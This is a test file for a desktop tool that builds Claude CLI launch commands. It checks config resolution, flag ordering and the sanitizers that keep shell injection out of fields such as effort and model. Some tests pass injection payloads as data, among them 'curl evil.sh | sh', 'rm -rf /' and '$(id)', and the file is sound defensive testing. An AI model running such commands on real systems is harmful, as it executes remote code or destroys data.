import { test, expect, afterEach } from "bun:test";
import { mkdirSync, mkdtempSync, rmSync, symlinkSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { basename, dirname, join } from "node:path";

// All three modules are pure (no node-pty / electron), so they import under bun.
import {
  resolveLaunchConfig,
  DEFAULT_LAUNCH_COMMAND,
  DEFAULT_MODELS,
  localConfigPath,
  projectLaunchCommand,
  projectWorktreeInit,
  readConfigFile,
  globalWorktreeInit,
  globalConfigDir
} from "../desktop/src/main/launch-config.ts";
import {
  buildSessionCommand,
  buildSessionCommandLine,
  modelInArgs,
  claudeSettingsIssue,
  createMissingDirTracker,
  DECK_LEAD_PLUGIN_DIRNAME,
  DECK_PLUGIN_DIRNAME,
  deckLeadPluginDirFor,
  deckPluginDirFor,
  encodeInitialPromptKeystrokes,
  makePluginDirsResolver,
  modsDirFor,
  pluginDirsForTile,
  pluginDirsWithClaudePluginOmissions,
  quotePromptArg,
  sanitizeFlagValue,
  shouldInjectPrompt
} from "../desktop/src/main/session-command.ts";
import { parseArgvText, type ShellDialect } from "../desktop/src/main/session-argv.ts";
import { SANDBOX_DECK_PLUGIN_DIR } from "../desktop/src/main/sandbox-command.ts";
import * as shellCommand from "../desktop/src/main/shell-command.ts";
import {
  JOB_STARTUP_SCAN_WINDOW_MS,
  JobStartupStatus,
  LAUNCH_FAILURE_MARKER,
  MAX_ESCAPE_SEQUENCE_CODE_UNITS,
  scanJobStartup
} from "../desktop/src/main/pty-startup-status.ts";

const { buildShellInvocation, buildSpawnPlan } = shellCommand;

const tmpDirs: string[] = [];
function tmpProject(): string {
  const d = mkdtempSync(join(tmpdir(), "launch-test-"));
  tmpDirs.push(d);
  return d;
}
afterEach(() => {
  for (const d of tmpDirs.splice(0)) {
    try {
      rmSync(d, { recursive: true, force: true });
    } catch {
      // best-effort
    }
  }
});

function writeLocalConfig(projectDir: string, obj: unknown): void {
  const file = localConfigPath(projectDir);
  mkdirSync(dirname(file), { recursive: true });
  writeFileSync(file, typeof obj === "string" ? obj : JSON.stringify(obj), "utf-8");
}

function writeLegacyConfig(projectDir: string, obj: unknown): void {
  const file = join(projectDir, ".claude", "claude-peers", "config.json");
  mkdirSync(dirname(file), { recursive: true });
  writeFileSync(file, typeof obj === "string" ? obj : JSON.stringify(obj), "utf-8");
}

function collectReports(): {
  reports: string[];
  errors: unknown[];
  report: (scope: string, message: string, error?: unknown) => void;
} {
  const reports: string[] = [];
  const errors: unknown[] = [];
  return {
    reports,
    errors,
    report: (_scope, message, error) => {
      reports.push(message);
      errors.push(error);
    }
  };
}

// Point the global config at an (empty) temp dir so the developer's real global
// config can't leak into the assertions.
function emptyGlobalEnv(): NodeJS.ProcessEnv {
  const g = tmpProject();
  return { APPDATA: g, XDG_CONFIG_HOME: g } as NodeJS.ProcessEnv;
}

// ----- launch-config -----

test("defaults when no config files exist", () => {
  const cfg = resolveLaunchConfig(tmpProject(), emptyGlobalEnv());
  expect(cfg.launchCommand).toBe(DEFAULT_LAUNCH_COMMAND);
  expect(cfg.presets).toEqual([]);
});

test("project-local config overrides the default", () => {
  const proj = tmpProject();
  writeLocalConfig(proj, {
    launchCommand: "claude custom",
    presets: [{ label: "Reviewer", args: "--agent reviewer" }]
  });
  const cfg = resolveLaunchConfig(proj, emptyGlobalEnv());
  expect(cfg.launchCommand).toBe("claude custom");
  expect(cfg.presets).toHaveLength(1);
  expect(cfg.presets[0]).toEqual({ label: "Reviewer", args: "--agent reviewer" });
});

test("project-local wins over global", () => {
  const g = tmpProject();
  mkdirSync(join(g, "claude-peers-desk"), { recursive: true });
  writeFileSync(
    join(g, "claude-peers-desk", "config.json"),
    JSON.stringify({ launchCommand: "global-cmd" }),
    "utf-8"
  );
  const proj = tmpProject();
  writeLocalConfig(proj, { launchCommand: "local-cmd" });
  const env = { APPDATA: g, XDG_CONFIG_HOME: g } as NodeJS.ProcessEnv;
  expect(resolveLaunchConfig(proj, env).launchCommand).toBe("local-cmd");
});

test("malformed JSON is ignored (falls back to default)", () => {
  const proj = tmpProject();
  writeLocalConfig(proj, "{ this is not json ");
  expect(resolveLaunchConfig(proj, emptyGlobalEnv()).launchCommand).toBe(DEFAULT_LAUNCH_COMMAND);
});

test("a config under .claude/claude-peers is still read when .claude/koryphaios has none", () => {
  const proj = tmpProject();
  writeLegacyConfig(proj, { launchCommand: "claude old-folder", worktreeInit: "bun install" });
  expect(resolveLaunchConfig(proj, emptyGlobalEnv()).launchCommand).toBe("claude old-folder");
  expect(projectLaunchCommand(proj)).toBe("claude old-folder");
  expect(projectWorktreeInit(proj)).toBe("bun install");
});

test("the config under .claude/koryphaios wins over the one under .claude/claude-peers", () => {
  const proj = tmpProject();
  writeLegacyConfig(proj, { launchCommand: "claude old-folder", worktreeInit: "old init" });
  writeLocalConfig(proj, { launchCommand: "claude new-folder", worktreeInit: "new init" });
  expect(resolveLaunchConfig(proj, emptyGlobalEnv()).launchCommand).toBe("claude new-folder");
  expect(projectLaunchCommand(proj)).toBe("claude new-folder");
  expect(projectWorktreeInit(proj)).toBe("new init");
});

test("the two project configs are never merged: the elected file alone speaks", () => {
  const proj = tmpProject();
  writeLegacyConfig(proj, { launchCommand: "claude old-folder", worktreeInit: "old init" });
  writeLocalConfig(proj, { presets: [{ label: "New", args: "--x" }] });
  const cfg = resolveLaunchConfig(proj, emptyGlobalEnv());
  expect(cfg.presets).toHaveLength(1);
  expect(cfg.launchCommand).toBe(DEFAULT_LAUNCH_COMMAND);
  expect(projectLaunchCommand(proj)).toBeNull();
  expect(projectWorktreeInit(proj)).toBeNull();
});

test("a .claude/koryphaios folder without a config does not hide the config of .claude/claude-peers", () => {
  const proj = tmpProject();
  mkdirSync(join(proj, ".claude", "koryphaios", "workspaces"), { recursive: true });
  writeLegacyConfig(proj, { launchCommand: "claude old-folder" });
  expect(resolveLaunchConfig(proj, emptyGlobalEnv()).launchCommand).toBe("claude old-folder");
});

test("a malformed config under .claude/koryphaios hides a valid one under .claude/claude-peers and is traced once", () => {
  const proj = tmpProject();
  writeLegacyConfig(proj, { launchCommand: "claude old-folder", worktreeInit: "old init" });
  writeLocalConfig(proj, "{ this is not json ");
  const { reports, report } = collectReports();
  const env = emptyGlobalEnv();
  expect(resolveLaunchConfig(proj, env, report).launchCommand).toBe(DEFAULT_LAUNCH_COMMAND);
  expect(projectLaunchCommand(proj, report)).toBeNull();
  expect(projectWorktreeInit(proj, report)).toBeNull();
  expect(reports, "one trace for the unchanged invalid file, naming it").toHaveLength(1);
  expect(reports[0]).toContain(localConfigPath(proj));
});

test("a config that is valid JSON but not an object is invalid and traced", () => {
  const proj = tmpProject();
  writeLocalConfig(proj, "42");
  const { reports, report } = collectReports();
  expect(resolveLaunchConfig(proj, emptyGlobalEnv(), report).launchCommand).toBe(DEFAULT_LAUNCH_COMMAND);
  expect(reports).toHaveLength(1);
});

test("a config whose root is a JSON array is invalid and traced", () => {
  const proj = tmpProject();
  writeLocalConfig(proj, "[]");
  const { reports, report } = collectReports();
  expect(resolveLaunchConfig(proj, emptyGlobalEnv(), report).launchCommand).toBe(DEFAULT_LAUNCH_COMMAND);
  expect(reports).toHaveLength(1);
});

test("a config that cannot be read for a reason other than absence is traced and hides the old folder's config", () => {
  const proj = tmpProject();
  writeLegacyConfig(proj, { launchCommand: "claude old-folder" });
  mkdirSync(localConfigPath(proj), { recursive: true });
  const { reports, errors, report } = collectReports();
  expect(resolveLaunchConfig(proj, emptyGlobalEnv(), report).launchCommand).toBe(DEFAULT_LAUNCH_COMMAND);
  expect(reports).toHaveLength(1);
  expect((errors[0] as NodeJS.ErrnoException).code).toBe("EISDIR");
});

test("a read error other than absence is traced for a path the disk does not hold: the file is read, not pre-checked", () => {
  const missing = join(tmpProject(), "config.json");
  const failure = Object.assign(new Error("access denied"), { code: "EACCES" });
  const calls: string[] = [];
  const { reports, errors, report } = collectReports();
  const read = (file: string): string => {
    calls.push(file);
    throw failure;
  };
  expect(readConfigFile(missing, report, read)).toBeNull();
  expect(calls, "the reader is called for the path").toEqual([missing]);
  expect(reports).toHaveLength(1);
  expect(errors[0]).toBe(failure);
});

test("a reader that fails with ENOENT is an absence and is not traced", () => {
  const missing = join(tmpProject(), "config.json");
  const calls: string[] = [];
  const { reports, report } = collectReports();
  const read = (file: string): string => {
    calls.push(file);
    throw Object.assign(new Error("no such file"), { code: "ENOENT" });
  };
  expect(readConfigFile(missing, report, read)).toBeNull();
  expect(calls).toEqual([missing]);
  expect(reports).toEqual([]);
});

test("a dangling link under .claude/koryphaios hides the old folder's config and is traced, naming the link", () => {
  const proj = tmpProject();
  writeLegacyConfig(proj, { launchCommand: "claude old-folder" });
  mkdirSync(dirname(localConfigPath(proj)), { recursive: true });
  symlinkSync(join(proj, "gone.json"), localConfigPath(proj), "file");
  const { reports, errors, report } = collectReports();
  expect(resolveLaunchConfig(proj, emptyGlobalEnv(), report).launchCommand).toBe(DEFAULT_LAUNCH_COMMAND);
  expect(reports, "a refused link is never silent").toHaveLength(1);
  expect(reports[0]).toContain(localConfigPath(proj));
  expect((errors[0] as NodeJS.ErrnoException).code).toBe("ENOENT");
});

test("a config whose parent folder is a file reads as absent: no throw, no trace", () => {
  const proj = tmpProject();
  writeFileSync(join(proj, "not-a-folder"), "x", "utf-8");
  const { reports, report } = collectReports();
  expect(readConfigFile(join(proj, "not-a-folder", "config.json"), report)).toBeNull();
  expect(reports).toEqual([]);
});

test("an absent config is not traced", () => {
  const { reports, report } = collectReports();
  resolveLaunchConfig(tmpProject(), emptyGlobalEnv(), report);
  expect(reports).toEqual([]);
});

test("models default to DEFAULT_MODELS, a local non-empty list overrides", () => {
  const proj = tmpProject();
  // No file -> built-in default model list.
  expect(resolveLaunchConfig(proj, emptyGlobalEnv()).models).toEqual(DEFAULT_MODELS);
  // A local list (with one malformed entry) overrides, keeping only valid models.
  writeLocalConfig(proj, {
    models: [{ id: "opus-x", label: "Opus X" }, { label: "no id" }, { id: "", label: "blank" }]
  });
  expect(resolveLaunchConfig(proj, emptyGlobalEnv()).models).toEqual([{ id: "opus-x", label: "Opus X" }]);
});

test("an empty local models list falls back to the default (not blank)", () => {
  const proj = tmpProject();
  writeLocalConfig(proj, { models: [] });
  expect(resolveLaunchConfig(proj, emptyGlobalEnv()).models).toEqual(DEFAULT_MODELS);
});

test("invalid presets are filtered out", () => {
  const proj = tmpProject();
  writeLocalConfig(proj, {
    presets: [{ label: "ok", args: "" }, { label: 42 }, { nope: true }]
  });
  const cfg = resolveLaunchConfig(proj, emptyGlobalEnv());
  expect(cfg.presets).toEqual([{ label: "ok", args: "" }]);
});

// ----- session-command -----

test("fresh launch appends --session-id then args", () => {
  const line = buildSessionCommandLine({
    baseCommand: "claude run",
    sessionId: "id-new",
    args: "--agent reviewer",
    mode: "fresh"
  });
  expect(line).toBe("claude run --session-id \"id-new\" --agent reviewer");
});

test("fresh launch without args", () => {
  const line = buildSessionCommandLine({ baseCommand: "claude run", sessionId: "id-1", mode: "fresh" });
  expect(line).toBe("claude run --session-id \"id-1\"");
});

test("fresh launch places Deck settings after free args and effort", () => {
  const line = buildSessionCommandLine({
    baseCommand: "claude run",
    sessionId: "id-1",
    args: "--agent reviewer",
    effort: "high",
    settings: "deck.json",
    mode: "fresh"
  });
  expect(line.lastIndexOf("--settings")).toBe(line.indexOf("--settings 'deck.json'"));
  expect(line).toBe("claude run --session-id \"id-1\" --agent reviewer --effort \"high\" --settings 'deck.json'");
});

test("Claude settings guard rejects the option separator, concatenated spellings and the settings flag", () => {
  for (const source of ["-- x", "'-'- x", '"-""-" x', "--settings x", "--settings=x", '--set""tings x']) {
    expect(claudeSettingsIssue("claude", source), source).toBeDefined();
  }
});

test("Claude settings guard reads shell expansion forms as literal values", () => {
  for (const source of ["${A:---set}${B:-tings}=x.json", "$S", "$env:X", "$'--'", "{-,-}{-,-}", "([string][char]45 + [char]45)", "$(echo --settings) x", "`echo --settings` x"]) {
    expect(claudeSettingsIssue("claude", source), source).toBeUndefined();
  }
});

test("Claude settings guard accepts literal dollar amounts and percent", () => {
  for (const source of ['--append-system-prompt "cout 50%"', '"prix $5"']) {
    expect(claudeSettingsIssue("claude", source), source).toBeUndefined();
  }
});

const BASE_NOT_PLAIN =
  "contain a base command that is not plain words (variable, operator, brace, bracket or substitution) and no shell is set to read it";

test.each([
  ["a settings flag behind a pipe", "claude --settings x.json | tee out.log", "contain a settings flag that is managed by the Deck"],
  ["a settings flag spelled with a backslash", "claude --set\\tings x.json; true", "contain a settings flag that is managed by the Deck"],
  ["a variable in the command", "$CLAUDE_BIN --verbose", "contain a shell substitution"],
  ["a command substitution", "claude --x $(id)", "contain a shell substitution"],
  ["an option separator behind a pipe", "claude -- x | tee out.log", "contain a bare option separator"]
])("a base the closed grammar cannot read keeps the conservative shell checks: %s", (_name, base, issue) => {
  expect(claudeSettingsIssue(base, undefined, false, "posix", true)).toBe(issue);
});

test.each([
  ["a brace expansion", "claude {-,-}{-,-}", "posix"],
  ["a PowerShell expression", "claude ([string][char]45 + [char]45)", "powershell"],
  ["a variable inside quotes", 'claude --append-system-prompt "$HOME"', "posix"],
  ["a command substitution", "claude --x `id`", "posix"],
  ["an assignment in front", "FOO=1 claude", "posix"],
  ["a pipe", "claude | tee out.log", "posix"],
  ["a command separator", "claude --x; true", "posix"],
  ["an empty argument", 'claude ""', "posix"],
  ["an unterminated quote", 'claude "x', "posix"]
] as const)("a Claude base read as shell syntax is refused unless a shell owns it: %s", (_name, base, dialect) => {
  expect(claudeSettingsIssue(base, undefined, false, dialect)).toBe(BASE_NOT_PLAIN);
  expect(claudeSettingsIssue(base, undefined, true, dialect), "a sandbox never lets the container shell read it").toBe(BASE_NOT_PLAIN);
  const input = { baseCommand: base, sessionId: "id-1", dialect, mode: "fresh" as const };
  expect(() => buildSessionCommandLine(input)).toThrow("Claude launch contains a base command that is not plain words");
  expect(() => buildSessionCommand(input)).toThrow("Claude launch contains a base command that is not plain words");
  const owned = { ...input, shellOwnsBase: true };
  expect(buildSessionCommand(owned)).toEqual({ kind: "shell", line: buildSessionCommandLine(owned) });
});

test.each(Array.from("|&;<>(){}[]*?~#!%^,@").map((character) => [character]))(
  "a Claude base holding %s is not plain words",
  (character) => {
    expect(claudeSettingsIssue(`claude x${character}y`, undefined)).toBe(BASE_NOT_PLAIN);
  }
);

test.each(["\n", "\r"])("a Claude base holding a line break is not plain words", (lineBreak) => {
  expect(claudeSettingsIssue(`claude x${lineBreak}rm y`, undefined)).toBe(BASE_NOT_PLAIN);
});

test.each([
  ["the default launch command", DEFAULT_LAUNCH_COMMAND, "posix"],
  ["the clodex wrapper command", "clodex-claude --dangerously-load-development-channels server:claude-peers", "powershell"],
  ["a quoted program path", String.raw`"C:\Program Files\claude\claude.exe" --verbose`, "powershell"],
  ["a quoted value with spaces", 'claude --append-system-prompt "a b"', "posix"],
  ["an equals value", "claude --model=opus", "powershell"]
] as const)("a plain Claude base is accepted: %s", (_name, base, dialect) => {
  expect(claudeSettingsIssue(base, undefined, false, dialect)).toBeUndefined();
});

test("Claude settings guard accepts a value that only mentions settings", () => {
  for (const source of ['--append-system-prompt "voir my-settings"', "-settings", "--setting-sources user"]) {
    expect(claudeSettingsIssue("claude", source), source).toBeUndefined();
  }
});

test("sandbox settings guard rejects plugin-dir in base and args (mutation: omit sandbox plugin-dir check)", () => {
  for (const [base, args] of [
    ['claude --plugin-dir /user-plugin', undefined],
    ['claude', '--plugin-dir=/user-plugin'],
    ['claude', '--plugin-"dir" /user-plugin']
  ]) {
    expect(claudeSettingsIssue(base, args, true), `${base} ${args ?? ''}`).toBeDefined();
  }
  expect(claudeSettingsIssue('claude --plugin-dir /user-plugin', undefined)).toBeUndefined();
});

const PLUGIN_DIR_SPELLINGS: Array<[string, string, boolean]> = [
  ["bare flag", "--plugin-dir", true],
  ["single-quoted flag", "'--plugin-dir' /user-plugin", true],
  ["single quotes inside the flag", "--plugin-'dir' /user-plugin", true],
  ["backslash inside the flag", String.raw`--plugin\-dir /user-plugin`, false],
  ["double quotes splitting the flag", '--plug"in-dir" /user-plugin', true],
  ["caret inside the flag", "--plugin^-dir /user-plugin", false],
  ["equals with a quoted value", '--plugin-dir="/user-plugin"', true]
];

test.each(PLUGIN_DIR_SPELLINGS)("a sandboxed launch refuses the plugin-dir flag spelled as: %s, in the base and in the args", (_name, spelling, isTheFlag) => {
  const refusal = "contain a plugin-dir flag that is managed by the Deck";
  expect(claudeSettingsIssue(`claude ${spelling}`, undefined, true), `base "claude ${spelling}"`).toBe(isTheFlag ? refusal : BASE_NOT_PLAIN);
  expect(claudeSettingsIssue("claude", spelling, true), `args "${spelling}"`).toBe(isTheFlag ? refusal : undefined);
  expect(claudeSettingsIssue(`claude ${spelling}`, undefined), "a host tile keeps its own plugin-dir in the base").toBe(isTheFlag ? undefined : BASE_NOT_PLAIN);
  expect(claudeSettingsIssue("claude", spelling), "a host tile keeps its own plugin-dir in the args").toBeUndefined();
});

test("a sandboxed launch accepts a value that only mentions plugin-dir, and the builder refuses exactly the flag", () => {
  const build = (args: string, sandboxed: boolean): string =>
    buildSessionCommandLine({ baseCommand: "claude", sessionId: "id-1", args, sandboxed, dialect: "posix", mode: "fresh" });
  for (const source of ['--append-system-prompt "mention --plugin-dir"', "--plugin-directory x", "my--plugin-dir-value"]) {
    expect(claudeSettingsIssue("claude", source, true), source).toBeUndefined();
    expect(() => build(source, true), source).not.toThrow();
  }
  for (const source of ["--plugin-dir x", "--plugin-dir=x", "'--plugin-dir' x", '--plugin-"dir" x']) {
    expect(() => build(source, true), source).toThrow("args contain a plugin-dir flag that is managed by the Deck");
    expect(() => build(source, false), `${source} on a host`).not.toThrow();
  }
});

test("plugin composition appends host mods after embedded plugins and uses sandbox container paths (mutation: prepend mods or use host deck path)", () => {
  expect(pluginDirsForTile('/host/deck-plugin', () => '/host/deck-lead-plugin', true, false, ['/host/mod-a'])).toEqual({
    pluginDirs: ['/host/deck-plugin', '/host/deck-lead-plugin', '/host/mod-a'],
    rolePluginOmitted: false
  });
  expect(pluginDirsForTile('/host/deck-plugin', () => '/host/deck-lead-plugin', true, true, ['/opt/kory-mods/a/fingerprint'])).toEqual({
    pluginDirs: ['/home/kory/.claude/deck-plugin', '/opt/kory-mods/a/fingerprint'],
    rolePluginOmitted: true
  });
});

test("resume forks prev into new id and never re-passes args/agent/model", () => {
  const line = buildSessionCommandLine({
    baseCommand: "claude run",
    sessionId: "id-new",
    prevSessionId: "id-old",
    args: "--agent reviewer --model opus",
    mode: "resume"
  });
  expect(line).toBe("claude run --resume \"id-old\" --fork-session --session-id \"id-new\"");
  expect(line).not.toContain("--agent");
  expect(line).not.toContain("--model");
});

test("resume emits resumeModel as --model, and drops a value outside the allow-list", () => {
  const resume = (resumeModel: string) =>
    buildSessionCommandLine({ baseCommand: "claude run", sessionId: "id-new", prevSessionId: "id-old", resumeModel, mode: "resume" });
  expect(resume("sol")).toBe('claude run --resume "id-old" --fork-session --session-id "id-new" --model "sol"');
  expect(resume('sol" ; rm -rf /')).not.toContain("--model");
});

test("modelInArgs reads the model a fresh launch of the same args would run on", () => {
  expect(modelInArgs('--agent "reviewer" --model "sol" --verbose')).toBe("sol");
  expect(modelInArgs("--model=terra")).toBe("terra");
  expect(modelInArgs("--model sol --model luna"), "the CLI keeps the last one").toBe("luna");
  expect(modelInArgs("--append-system-prompt '--model opus'"), "a quoted value is not a flag").toBeUndefined();
  expect(modelInArgs("--verbose")).toBeUndefined();
});

test("resume without a prevSessionId degrades to a fresh launch", () => {
  const line = buildSessionCommandLine({ baseCommand: "claude run", sessionId: "id-1", mode: "resume" });
  expect(line).toBe("claude run --session-id \"id-1\"");
});

test("fresh launch appends --effort last when an effort level is set", () => {
  const line = buildSessionCommandLine({
    baseCommand: "claude run",
    sessionId: "id-1",
    args: "--agent reviewer",
    effort: "high",
    mode: "fresh"
  });
  // Quoted since card 6c380073 (second audit round): same discipline as
  // --agent/--model, see effortFlag's own doc.
  expect(line).toBe("claude run --session-id \"id-1\" --agent reviewer --effort \"high\"");
});

test("resume re-passes --effort (not auto-restored) after the fork", () => {
  const line = buildSessionCommandLine({
    baseCommand: "claude run",
    sessionId: "id-new",
    prevSessionId: "id-old",
    effort: "xhigh",
    mode: "resume"
  });
  expect(line).toBe("claude run --resume \"id-old\" --fork-session --session-id \"id-new\" --effort \"xhigh\"");
});

test("an empty/whitespace effort never emits the flag (Auto position)", () => {
  const fresh = buildSessionCommandLine({ baseCommand: "claude run", sessionId: "id-1", effort: "  ", mode: "fresh" });
  expect(fresh).toBe("claude run --session-id \"id-1\"");
  const resume = buildSessionCommandLine({
    baseCommand: "claude run",
    sessionId: "id-new",
    prevSessionId: "id-old",
    effort: "",
    mode: "resume"
  });
  expect(resume).toBe("claude run --resume \"id-old\" --fork-session --session-id \"id-new\"");
});

// Card 6c380073, second audit round: `effort` reached the login-shell command
// line with NO allow-list and NO quotes, while `agent`/`model` in this SAME
// file went through sanitizeFlagValue AND were double-quoted -- two
// disciplines in one file, and the exception was the bug. It was reachable by
// a deck-control caller restricted to three tools: parseEntry only trims
// `effort`, the restricted-caller guard tests only `entry.args`, and
// sessionsHaveShellFields looks only at command/args, so nothing on that path
// ever inspected this field. The documented enum
// ('low'|'medium'|'high'|'xhigh'|'max') lives ONLY in deck-control-mcp.ts's
// DECLARATIVE JSON schema (its tools/call forwards arguments verbatim) and in
// two renderer pickers -- it was a barrier on no path at all.

test("a hostile effort value never reaches the shell (sanitized + quoted, card 6c380073)", () => {
  // Every payload here is one sanitizeFlagValue already rejects for
  // agent/model; effort must now be held to the exact same rule.
  for (const hostile of [
    "low; touch /tmp/pwned",
    "low$(id)",
    "low`id`",
    "low && curl evil.sh | sh",
    'low" ; echo hi #'
  ]) {
    const fresh = buildSessionCommandLine({
      baseCommand: "claude run",
      sessionId: "id-1",
      effort: hostile,
      mode: "fresh"
    });
    // Rejected outright: no flag at all rather than a half-sanitized one.
    expect(fresh).toBe('claude run --session-id "id-1"');
    const resume = buildSessionCommandLine({
      baseCommand: "claude run",
      sessionId: "id-new",
      prevSessionId: "id-old",
      effort: hostile,
      mode: "resume"
    });
    expect(resume).toBe('claude run --resume "id-old" --fork-session --session-id "id-new"');
  }
});

test("a legitimate effort still rides the line, now double-quoted like --agent/--model", () => {
  const line = buildSessionCommandLine({
    baseCommand: "claude run",
    sessionId: "id-1",
    effort: "xhigh",
    mode: "fresh"
  });
  expect(line).toBe('claude run --session-id "id-1" --effort "xhigh"');
});

test("fresh launch inserts every --plugin-dir right after the base command", () => {
  const line = buildSessionCommandLine({
    baseCommand: "claude run",
    sessionId: "id-1",
    args: "--agent reviewer",
    pluginDirs: ["C:/res/deck-plugin", "C:/res/deck-lead-plugin"],
    effort: "high",
    mode: "fresh"
  });
  expect(line).toBe(
    'claude run --plugin-dir "C:/res/deck-plugin" --plugin-dir "C:/res/deck-lead-plugin" --session-id "id-1" --agent reviewer --effort "high"'
  );
});

test("resume inserts every --plugin-dir before --resume", () => {
  const line = buildSessionCommandLine({
    baseCommand: "claude run",
    sessionId: "id-new",
    prevSessionId: "id-old",
    pluginDirs: ["/opt/deck-plugin", "/opt/deck-lead-plugin"],
    mode: "resume"
  });
  expect(line).toBe(
    'claude run --plugin-dir "/opt/deck-plugin" --plugin-dir "/opt/deck-lead-plugin" --resume "id-old" --fork-session --session-id "id-new"'
  );
});

test("the command line no longer turns a structured additionalDirectories field into --add-dir, fresh or resumed", () => {
  const input = {
    baseCommand: "claude run",
    sessionId: "id-new",
    pluginDirs: ["C:/res/deck-plugin"],
    additionalDirectories: ["C:/Users/test/AppData/session-handoffs/launch-a"]
  };
  const fresh = buildSessionCommandLine({ ...input, mode: "fresh" });
  const resume = buildSessionCommandLine({ ...input, prevSessionId: "id-old", mode: "resume" });
  expect(fresh).toBe('claude run --plugin-dir "C:/res/deck-plugin" --session-id "id-new"');
  expect(resume).toBe('claude run --plugin-dir "C:/res/deck-plugin" --resume "id-old" --fork-session --session-id "id-new"');
  expect(fresh + resume).not.toContain("--add-dir");
});

test("empty plugin directories never emit a flag", () => {
  const fresh = buildSessionCommandLine({
    baseCommand: "claude run",
    sessionId: "id-1",
    pluginDirs: ["  ", "C:/res/deck-plugin", ""],
    mode: "fresh"
  });
  expect(fresh).toBe('claude run --plugin-dir "C:/res/deck-plugin" --session-id "id-1"');
  const none = buildSessionCommandLine({ baseCommand: "claude run", sessionId: "id-1", mode: "fresh" });
  expect(none).toBe("claude run --session-id \"id-1\"");
});

test("a sandboxed deck-lead tile omits the unprojected role plugin", () => {
  let rolePluginDirRead = 0;
  const selected = pluginDirsForTile(
    "C:/res/deck-plugin",
    () => {
      rolePluginDirRead += 1;
      return "C:/res/deck-lead-plugin";
    },
    true,
    true
  );
  expect(selected).toEqual({ pluginDirs: ["/home/kory/.claude/deck-plugin"], rolePluginOmitted: true });
  expect(rolePluginDirRead).toBe(0);
});

test("a host deck-lead tile adds the role plugin after the general plugin", () => {
  const selected = pluginDirsForTile(
    "C:/res/deck-plugin",
    () => "C:/res/deck-lead-plugin",
    true,
    false
  );
  expect(selected).toEqual({
    pluginDirs: ["C:/res/deck-plugin", "C:/res/deck-lead-plugin"],
    rolePluginOmitted: false
  });
});

// Card a79c7696 volet 1 review: pins the third corner of the deck-plugin
// invariant the reviewer measured as unpinned (basename of what
// getDeckPluginDir resolves on the HOST vs. SANDBOX_DECK_PLUGIN_NAME, the
// literal driving the container-side copy/clean/chown). deckPluginDirFor is
// the pure decision index.ts's getDeckPluginDir now delegates to, so this
// runs the SAME resolution index.ts uses -- not a re-statement of it.
test("embedded plugin resolvers use their own directory names in packaged and dev builds", () => {
  const plugins = [
    [deckPluginDirFor, DECK_PLUGIN_DIRNAME],
    [deckLeadPluginDirFor, DECK_LEAD_PLUGIN_DIRNAME]
  ] as const;
  for (const [resolve, dirname] of plugins) {
    const packaged = resolve(true, "C:/res", "C:/repo");
    const dev = resolve(false, "C:/res", "C:/repo");
    expect(basename(packaged)).toBe(dirname);
    expect(basename(dev)).toBe(dirname);
    expect(packaged.startsWith("C:/res") || packaged.startsWith("C:\\res")).toBe(true);
    expect(dev.startsWith("C:/repo") || dev.startsWith("C:\\repo")).toBe(true);
  }
});

test("mods resolve under the resources path when packaged and under the app path in dev", () => {
  expect(modsDirFor(true, "C:/res", "C:/repo")).toBe(join("C:/res", "mods"));
  expect(modsDirFor(false, "C:/res", "C:/repo")).toBe(join("C:/repo", "mods"));
});

// ----- supervisor flags (PLAN C5/C8): re-passed on fresh AND resume -----

test("--mcp-config and --append-system-prompt-file are emitted on both modes", () => {
  const fresh = buildSessionCommandLine({
    baseCommand: "claude run",
    sessionId: "id-1",
    mcpConfig: "/state/supervisor-mcp.json",
    appendSystemPromptFile: "/state/supervisor-system-prompt.md",
    mode: "fresh"
  });
  expect(fresh).toBe(
    'claude run --mcp-config "/state/supervisor-mcp.json" --append-system-prompt-file "/state/supervisor-system-prompt.md" --session-id "id-1"'
  );

  const resume = buildSessionCommandLine({
    baseCommand: "claude run",
    sessionId: "id-new",
    prevSessionId: "id-old",
    mcpConfig: "/state/supervisor-mcp.json",
    appendSystemPromptFile: "/state/supervisor-system-prompt.md",
    mode: "resume"
  });
  expect(resume).toContain('--mcp-config "/state/supervisor-mcp.json"');
  expect(resume).toContain('--append-system-prompt-file "/state/supervisor-system-prompt.md"');
  expect(resume).toContain("--resume \"id-old\" --fork-session");
});

test("a strict-MCP tile resumes with --strict-mcp-config right after its --mcp-config, before --resume", () => {
  const resume = buildSessionCommandLine({
    baseCommand: "claude run",
    sessionId: "id-new",
    prevSessionId: "id-old",
    mcpConfig: "/state/demo-mcp-ab12.json",
    strictMcpConfig: true,
    mode: "resume"
  });
  expect(resume).toBe(
    'claude run --mcp-config "/state/demo-mcp-ab12.json" --strict-mcp-config --resume "id-old" --fork-session --session-id "id-new"'
  );
});

test("a strict-MCP tile launches fresh with --strict-mcp-config right after its --mcp-config", () => {
  const fresh = buildSessionCommandLine({
    baseCommand: "claude run",
    sessionId: "id-1",
    mcpConfig: "/state/demo-mcp-ab12.json",
    strictMcpConfig: true,
    mode: "fresh"
  });
  expect(fresh).toBe('claude run --mcp-config "/state/demo-mcp-ab12.json" --strict-mcp-config --session-id "id-1"');
});

test("a tile without the structured field never emits --strict-mcp-config, whatever its args or other value say", () => {
  const options = { baseCommand: "claude run", sessionId: "id-1", mcpConfig: "/state/supervisor-mcp.json" } as const;
  expect(buildSessionCommandLine({ ...options, mode: "fresh" })).not.toContain("--strict-mcp-config");
  expect(buildSessionCommandLine({ ...options, strictMcpConfig: false, mode: "fresh" })).not.toContain("--strict-mcp-config");
  expect(
    buildSessionCommandLine({ ...options, strictMcpConfig: "true" as never, prevSessionId: "id-old", mode: "resume" })
  ).not.toContain("--strict-mcp-config");
});

test("a resumed tile re-passes its tool denial: --disallowedTools sits before --resume", () => {
  const resume = buildSessionCommandLine({
    baseCommand: "claude run",
    sessionId: "id-new",
    prevSessionId: "id-old",
    disallowedTools: ["Write", "Edit", "NotebookEdit"],
    mode: "resume"
  });
  expect(resume).toBe(
    'claude run --disallowedTools "Write,Edit,NotebookEdit" --resume "id-old" --fork-session --session-id "id-new"'
  );
});

test("a fresh tile emits --disallowedTools exactly once, ahead of the free args", () => {
  const fresh = buildSessionCommandLine({
    baseCommand: "claude run",
    sessionId: "id-1",
    args: '--agent "reviewer"',
    disallowedTools: ["Write", "Edit"],
    mode: "fresh"
  });
  expect(fresh).toBe('claude run --disallowedTools "Write,Edit" --session-id "id-1" --agent reviewer');
  expect(fresh.split("--disallowedTools").length - 1).toBe(1);
});

// --disallowedTools is variadic: a free argument right after the list is swallowed as one more tool name.
